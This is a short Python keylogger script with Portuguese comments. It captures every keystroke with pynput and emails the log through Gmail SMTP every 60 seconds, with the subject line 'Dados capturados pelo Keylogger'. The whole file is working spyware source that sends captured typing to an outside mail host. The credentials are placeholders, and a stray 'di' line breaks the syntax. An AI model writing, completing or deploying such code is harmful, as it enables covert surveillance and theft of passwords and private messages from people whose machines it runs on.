from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""

#CONFIGURÇÕES do EMAIL
EMAIL_ORIGEM = "adicione um email válido aqui"
EMAIL_DESTINO = "adicione um email válido aqui"
SENHA_EMAIL = "adicione a senha do email aqui"

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['Subject'] = "Dados capturados pelo Keylogger"
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO

        try:
            server = smtplib.SMTP('smtp.gmail.com', 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro ao enviar email", e)

        log = ""

    #Agendar o envio a cada 60 segundos
    Timer(60, enviar_email).start()
di
def on_press(key):
    global log
    try:
        if key.char is not None:
            log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.backspace:
            log += "[<]"
        else:
            pass

# Iniciar o envio automático e o listener do teclado
enviar_email()

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()